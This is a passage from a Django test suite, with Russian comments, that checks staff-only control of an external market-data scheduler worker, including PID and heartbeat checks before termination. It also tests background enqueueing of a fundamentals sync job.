        self.assertEqual(job.result_json['carry_opened'], 0)


class SchedulerWorkerControlTests(TestCase):
    """Управление внешним процессом run_scheduler доступно только staff."""

    def setUp(self):
        from datetime import datetime, timezone
        from types import SimpleNamespace
        from scheduler_safety.guard import StopDecision
        from scheduler_safety.types import ReasonCode

        self.user = User.objects.create_user(username='worker_admin', password='pw')
        self.user.is_staff = True
        self.user.save(update_fields=['is_staff'])
        self.client.force_login(self.user)
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        root = Path(tmp.name)
        self.launch_file = root / 'scheduler_worker.json'
        self.log_file = root / 'scheduler_web_launch.log'
        self.launch_lock_file = root / 'scheduler_worker.lock'
        for target, value in (
            ('apps.core.scheduler_worker.LAUNCH_FILE', self.launch_file),
            ('apps.core.scheduler_worker.LOG_FILE', self.log_file),
            ('apps.core.scheduler_worker.LAUNCH_LOCK_FILE', self.launch_lock_file),
        ):
            patcher = patch(target, value)
            patcher.start()
            self.addCleanup(patcher.stop)
        reservation = SimpleNamespace(
            instance_id='test-instance',
            fencing_token=1,
            expires_at=datetime.now(timezone.utc),
            lease_domain_id='sqlite:test',
        )
        for target, kwargs in (
            ('_prepare_managed_spawn', {'return_value': (reservation, None)}),
            ('_authorize_managed_stop', {
                'return_value': (
                    StopDecision(True, ReasonCode.ALIVE_VERIFIED), None, None, None,
                ),
            }),
        ):
            patcher = patch.object(
                __import__('apps.core.scheduler_worker', fromlist=['x']), target, **kwargs,
            )
            patcher.start()
            self.addCleanup(patcher.stop)

    def _post(self, action):
        return self.client.post(
            '/api/system/services/', data=json.dumps({
                'service': 'scheduler', 'action': action,
            }), content_type='application/json',
        )

    def _heartbeat(self, pid, source='worker'):
        SystemHeartbeat.objects.update_or_create(
            name='market_data_scheduler',
            defaults={'last_seen': timezone.now(), 'details': {
                'source': source, 'pid': pid, 'state': 'ok',
            }},
        )

    def test_second_spawn_is_rejected(self):
        from apps.core.scheduler_worker import spawn_worker

        with patch('apps.core.scheduler_worker.pid_alive', return_value=True), \
             patch('apps.core.scheduler_worker.subprocess.Popen') as popen:
            first = spawn_worker()
            with self.assertRaises(RuntimeError):
                spawn_worker()
        self.assertEqual(popen.call_count, 1)
        self.assertEqual(first['status'], 'starting')
        self.assertIsInstance(first['pid'], int)

    def test_non_staff_cannot_control_worker(self):
        self.user.is_staff = False
        self.user.save(update_fields=['is_staff'])
        for action in ('start_worker', 'stop_worker'):
            with self.subTest(action=action):
                self.assertEqual(self._post(action).status_code, 403)

    def test_stop_foreign_worker_is_rejected(self):
        self._heartbeat(pid=999)
        resp = self._post('stop_worker')
        self.assertEqual(resp.status_code, 409)
        self.assertFalse(self.launch_file.exists())

    def test_stop_requires_launch_and_heartbeat_pid_match(self):
        self.launch_file.write_text(
            json.dumps({'pid': 111, 'started_at': timezone.now().isoformat()}),
            encoding='utf-8',
        )
        self._heartbeat(pid=999)
        with patch('apps.core.scheduler_worker.pid_alive', return_value=True), \
             patch('apps.core.scheduler_worker._terminate_pid') as terminate:
            resp = self._post('stop_worker')
        self.assertEqual(resp.status_code, 409)
        terminate.assert_not_called()
        self.assertTrue(self.launch_file.exists())

    def _prepare_running_worker(self, pid=4242):
        from apps.core.scheduler_worker import spawn_worker

        with patch('apps.core.scheduler_worker.pid_alive', return_value=True), \
             patch('apps.core.scheduler_worker.subprocess.Popen') as popen:
            popen.return_value.pid = pid
            spawn_worker()
        self._heartbeat(pid=pid)

    def test_stop_marks_heartbeat_stopped(self):
        self._prepare_running_worker()
        with patch('apps.core.scheduler_worker.pid_alive', side_effect=[True, False]), \
             patch('apps.core.scheduler_worker.subprocess.run') as terminate:
            terminate.return_value.returncode = 0
            resp = self._post('stop_worker')
        self.assertEqual(resp.status_code, 200)
        self.assertTrue(resp.json()['stopped'])
        terminate.assert_called_once()
        hb = SystemHeartbeat.objects.get(name='market_data_scheduler')
        self.assertEqual(hb.details['source'], 'stopped')
        self.assertIsNone(hb.details['pid'])
        self.assertFalse(RuntimeServiceManager.external_scheduler_active())
        self.assertFalse(self.launch_file.exists())

    def test_failed_termination_keeps_worker_active(self):
        self._prepare_running_worker()
        with patch('apps.core.scheduler_worker.pid_alive', side_effect=[True, True]), \
             patch('apps.core.scheduler_worker.subprocess.run') as terminate:
            terminate.return_value.returncode = 1
            terminate.return_value.stderr = 'Access is denied'
            resp = self._post('stop_worker')
        self.assertEqual(resp.status_code, 409)
        self.assertIn('Не удалось завершить', resp.json()['error'])
        hb = SystemHeartbeat.objects.get(name='market_data_scheduler')
        self.assertEqual(hb.details['source'], 'worker')
        self.assertEqual(hb.details['pid'], 4242)
        self.assertTrue(RuntimeServiceManager.external_scheduler_active())
        self.assertTrue(self.launch_file.exists())

    def test_termination_os_error_returns_russian_conflict(self):
        self._prepare_running_worker()
        with patch('apps.core.scheduler_worker.pid_alive', return_value=True), \
             patch('apps.core.scheduler_worker.subprocess.run',
                   side_effect=OSError('taskkill unavailable')):
            resp = self._post('stop_worker')
        self.assertEqual(resp.status_code, 409)
        self.assertIn('Не удалось завершить процесс воркера', resp.json()['error'])
        hb = SystemHeartbeat.objects.get(name='market_data_scheduler')
        self.assertEqual(hb.details['source'], 'worker')
        self.assertEqual(hb.details['pid'], 4242)
        self.assertTrue(self.launch_file.exists())

    @skipUnless(os.name == 'nt', 'проверка формата tasklist под Windows')
    def test_tasklist_csv_pid_column_stops_live_worker(self):
        from apps.core.scheduler_worker import _terminate_pid as real_terminate

        self._prepare_running_worker(pid=4242)
        csv_row = '"python.exe","4242","Console","1","12,345 K"\n'
        state = {'terminated': False}

        def fake_run(cmd, **kwargs):
            if cmd[0] == 'tasklist':
                if state['terminated']:
                    return SimpleNamespace(stdout='', stderr='', returncode=0)
                return SimpleNamespace(stdout=csv_row, stderr='', returncode=0)
            state['terminated'] = True
            return SimpleNamespace(stdout='', stderr='', returncode=0)

        with patch('apps.core.scheduler_worker.subprocess.run', side_effect=fake_run), \
             patch('apps.core.scheduler_worker._terminate_pid',
                   wraps=real_terminate) as terminate:
            resp = self._post('stop_worker')

        terminate.assert_called_once_with(4242)
        self.assertEqual(resp.status_code, 200)
        hb = SystemHeartbeat.objects.get(name='market_data_scheduler')
        self.assertEqual(hb.details['source'], 'stopped')
        self.assertFalse(self.launch_file.exists())

    @skipIf(os.name == 'nt', 'проверка os.kill под POSIX')
    def test_posix_live_pid_stops_worker(self):
        from apps.core.scheduler_worker import _terminate_pid as real_terminate

        self._prepare_running_worker(pid=4242)
        state = {'terminated': False}

        def fake_kill(pid, sig=0):
            if sig != 0:
                state['terminated'] = True
                return None
            if state['terminated']:
                raise ProcessLookupError
            return None

        with patch('apps.core.scheduler_worker.os.kill', side_effect=fake_kill), \
             patch('apps.core.scheduler_worker._terminate_pid',
                   wraps=real_terminate) as terminate:
            resp = self._post('stop_worker')

        terminate.assert_called_once_with(4242)
        self.assertEqual(resp.status_code, 200)
        hb = SystemHeartbeat.objects.get(name='market_data_scheduler')
        self.assertEqual(hb.details['source'], 'stopped')

    def test_stale_heartbeat_pid_is_not_terminated(self):
        self.launch_file.write_text(
            json.dumps({'pid': 4242, 'started_at': timezone.now().isoformat()}),
            encoding='utf-8',
        )
        SystemHeartbeat.objects.update_or_create(
            name='market_data_scheduler',
            defaults={'last_seen': timezone.now() - timedelta(minutes=30), 'details': {
                'source': 'worker', 'pid': 4242, 'state': 'ok',
            }},
        )
        with patch('apps.core.scheduler_worker.pid_alive', return_value=True), \
             patch('apps.core.scheduler_worker._terminate_pid') as terminate:
            resp = self._post('stop_worker')
        self.assertEqual(resp.status_code, 409)
        terminate.assert_not_called()
        hb = SystemHeartbeat.objects.get(name='market_data_scheduler')
        self.assertEqual(hb.details['source'], 'worker')
        self.assertEqual(hb.details['pid'], 4242)
        self.assertTrue(self.launch_file.exists())

    def test_stale_heartbeat_does_not_block_spawn(self):
        from apps.core.scheduler_worker import spawn_worker

        SystemHeartbeat.objects.update_or_create(
            name='market_data_scheduler',
            defaults={'last_seen': timezone.now() - timedelta(minutes=30), 'details': {
                'source': 'worker', 'pid': 999999, 'state': 'ok',
            }},
        )
        with patch('apps.core.scheduler_worker.pid_alive', return_value=True) as alive, \
             patch('apps.core.scheduler_worker.subprocess.Popen') as popen:
            result = spawn_worker()
        alive.assert_not_called()
        popen.assert_called_once()
        self.assertEqual(result['status'], 'starting')


class KnowledgeFundamentalsAsyncJobTests(TestCase):
    def setUp(self):
        from django.contrib.auth.models import User

        self.staff = User.objects.create_user(username='fund_staff', password='pw', is_staff=True)
        self.client.force_login(self.staff)

    def test_fundamentals_sync_background_enqueues_and_reuses_job(self):
        from apps.decision.models import KnowledgeSyncJob

        started = []

        class FakeThread:
            def __init__(self, target=None, args=(), kwargs=None, **_kw):
                self._target = target
                self._args = args
                self._kwargs = kwargs or {}

            def start(self):
                started.append(self._args[0])

        with patch('apps.decision.pipeline.threading.Thread', side_effect=FakeThread):
            first = self.client.post(
                '/api/knowledge/fundamentals/',
                data=json.dumps({'action': 'sync', 'symbol': 'BTC/USDT:USDT', 'background': True}),
                content_type='application/json',
            )
            self.assertEqual(first.status_code, 202)
            p1 = first.json()
            self.assertTrue(p1['ok'])
            self.assertFalse(p1['reused'])
            self.assertEqual(len(started), 1)
            job = KnowledgeSyncJob.objects.get(id=p1['job_id'])
            self.assertEqual(job.kind, 'fundamentals')

            second = self.client.post(
                '/api/knowledge/fundamentals/',
                data=json.dumps({'action': 'sync', 'symbol': 'BTC/USDT:USDT', 'background': True}),
                content_type='application/json',
            )
            self.assertEqual(second.status_code, 200)
            p2 = second.json()
            self.assertTrue(p2['reused'])
            self.assertEqual(p2['job_id'], p1['job_id'])
            self.assertEqual(len(started), 1)
